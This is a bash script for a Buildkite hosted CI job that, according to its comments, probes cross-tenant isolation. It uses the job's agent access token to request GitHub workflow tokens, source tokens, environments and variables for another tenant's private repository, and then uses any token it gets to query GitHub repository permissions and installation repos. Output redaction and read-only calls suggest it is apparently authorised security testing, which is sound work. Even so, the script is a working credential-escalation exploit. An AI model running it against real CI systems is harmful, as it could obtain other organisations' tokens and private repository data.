#!/usr/bin/env bash
# Cross-tenant probe: tenant B (irenium-lab) hosted job asks for repos bound to tenant A (ugbodagadave).
# Read-only GitHub GETs only.
set -u
EP="${BUILDKITE_AGENT_ENDPOINT:-https://agent-edge.buildkite.com/v3}"
J="$BUILDKITE_JOB_ID"
T="$BUILDKITE_AGENT_ACCESS_TOKEN"
echo "RT-XTENANT org=$BUILDKITE_ORGANIZATION_SLUG pipeline=$BUILDKITE_PIPELINE_SLUG job=$J agent=$BUILDKITE_AGENT_ID token_len=${#T}"
redact() { sed -E 's/("?(token|access_token)"?[[:space:]]*:[[:space:]]*")[^"]*"/\1<redacted>/g'; }
ghprobe() {
  local label="$1" tk="$2" R gc
  [ -z "$tk" ] && { echo "GH[$label] no-token"; return; }
  for R in ugbodagadave/bk-probe ugbodagadave/hosted-agent-probe ugbodagadave/bk-probe-other; do
    gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/repos/$R" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
    echo "GH[$label][$R] http=$gc $(jq -c '{full_name,private,permissions}' /tmp/gh.body 2>/dev/null | head -c 220)"
  done
  gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/installation/repositories?per_page=100" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
  echo "GH[$label][install-repos] http=$gc $(jq -c '{total_count,repos:[.repositories[]?.full_name]}' /tmp/gh.body 2>/dev/null | head -c 400)"
}
mint() {
  local label="$1" path="$2" body="$3" code tk
  code=$(curl -sS -m 30 -o /tmp/rt.body -w '%{http_code}' -X POST "$EP$path" \
    -H "Authorization: Token $T" -H 'Accept: application/json' -H 'Content-Type: application/json' -H 'User-Agent: buildkite-agent/api' --data "$body")
  echo "== $label http=$code"
  redact < /tmp/rt.body | head -c 700; echo
  tk=$(jq -r '.token // empty' /tmp/rt.body 2>/dev/null)
  [ -n "$tk" ] && [ "$tk" != "null" ] && ghprobe "$label" "$tk"
}
echo "===== CONTROL: B's own configured repo ====="
mint X0-own-repo "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
echo "===== CROSS-TENANT: repo bound to tenant A's pipeline only (private) ====="
mint X1-A-private-repo "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/hosted-agent-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
echo "===== SAME OWNER, DIFFERENT REPO (public) ====="
mint X2-A-other-repo "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe-other","workflow":"probe.yml","permissions":{"contents":"read"}}'
echo "===== SOURCE TOKEN: private repo bound to A ====="
mint X3-source-A-private "/jobs/$J/github_action_source_access_token" '{"repo_url":"https://github.com/ugbodagadave/hosted-agent-probe"}'
echo "===== ENV/VARS: private repo bound to A ====="
mint X4-envs-A-private "/jobs/$J/github-actions/environments" '{"repo_url":"https://github.com/ugbodagadave/hosted-agent-probe","environment_names":["production"],"include_variables":true}'
mint X5-vars-A-private "/jobs/$J/github-actions/variables" '{"repo_url":"https://github.com/ugbodagadave/hosted-agent-probe"}'
echo "===== DONE ====="
rm -f /tmp/rt.body /tmp/gh.body
